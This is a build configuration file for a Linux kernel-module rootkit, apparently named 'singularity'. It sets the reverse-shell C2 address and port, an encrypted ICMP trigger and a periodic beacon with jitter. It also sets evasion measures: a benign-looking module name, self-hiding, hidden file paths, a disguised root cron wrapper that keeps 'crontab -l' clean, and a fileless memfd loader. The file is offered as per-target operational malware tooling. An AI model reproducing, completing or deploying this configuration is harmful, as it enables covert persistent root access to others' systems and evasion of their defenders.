# config.mk — per-target configuration
# Copy to config.mk and edit before running `make release`.
# All values are baked into the .ko, stager, and trigger at build time.

# C2 server IP (where the reverse shell connects to)
# For local testing use 127.0.0.1
C2_IP ?= 127.0.0.1

# C2 port (where the reverse shell connects)
# Use a port that blends with normal traffic on the target
C2_PORT ?= 8443

# ICMP trigger parameters
# legacy: no runtime consumer (trigger.py randomizes the ICMP sequence)
ICMP_MAGIC_SEQ ?= 1337
ICMP_MAGIC_PAYLOAD ?= SINGTRIG

# Trigger encryption secret (32 chars). Module decrypts the ICMP payload
# with this key; scripts/trigger.py encrypts with the same key.
# CHANGE THIS PER TARGET. Generate: head -c 32 /dev/urandom | base64 | head -c 32
TRIGGER_SECRET ?= singtrig-dev-secret-32-bytes-ok!
TRIGGER_SECRET_LEN ?= 32

# Module name (appears in lsmod before self-hide, and in /etc/modules-load.d/)
# Must not contain "singularity" or other identifying strings
MODULE_NAME ?= net_core_helper

# The revshell loader is embedded in the module (loader_blob.h): at trigger
# time it is written to a root-only tmpfs memfd and exec'd, never staged on disk.

# Stager path on target (the persistence stager binary)
# Deployed as a wrapper script with a system-plausible name; the cron
# line references the wrapper, so `crontab -l` shows no hidden-file paths.
STAGER_PATH ?= /var/lib/.config_helper
CRON_WRAPPER ?= /usr/local/sbin/system-cache-update

# Blob path on target (the encrypted .ko blob)
BLOB_PATH ?= /var/lib/.system_cache_data

# Cron tag (appears as comment in root crontab)
CRON_TAG ?= # SYS_CACHE_INIT

# Autonomous beacon — periodic call-home without ICMP trigger
# Set BEACON_ENABLED=0 to disable (default: enabled)
BEACON_ENABLED   ?= 1
BEACON_INTERVAL  ?= 3600    # seconds between beacons (default 1h)
BEACON_JITTER    ?= 20      # ±% random offset on interval
BEACON_MAX_BACKOFF ?= 86400 # max backoff cap (24h)
BEACON_STARTUP_JITTER ?= 300 # 0-N seconds random delay before first beacon

# Port variation per beacon/trigger — randomize within [C2_PORT, C2_PORT + range)
# Operator must listen on the full range; range=0 disables variation (single port)
C2_PORT_RANGE ?= 0
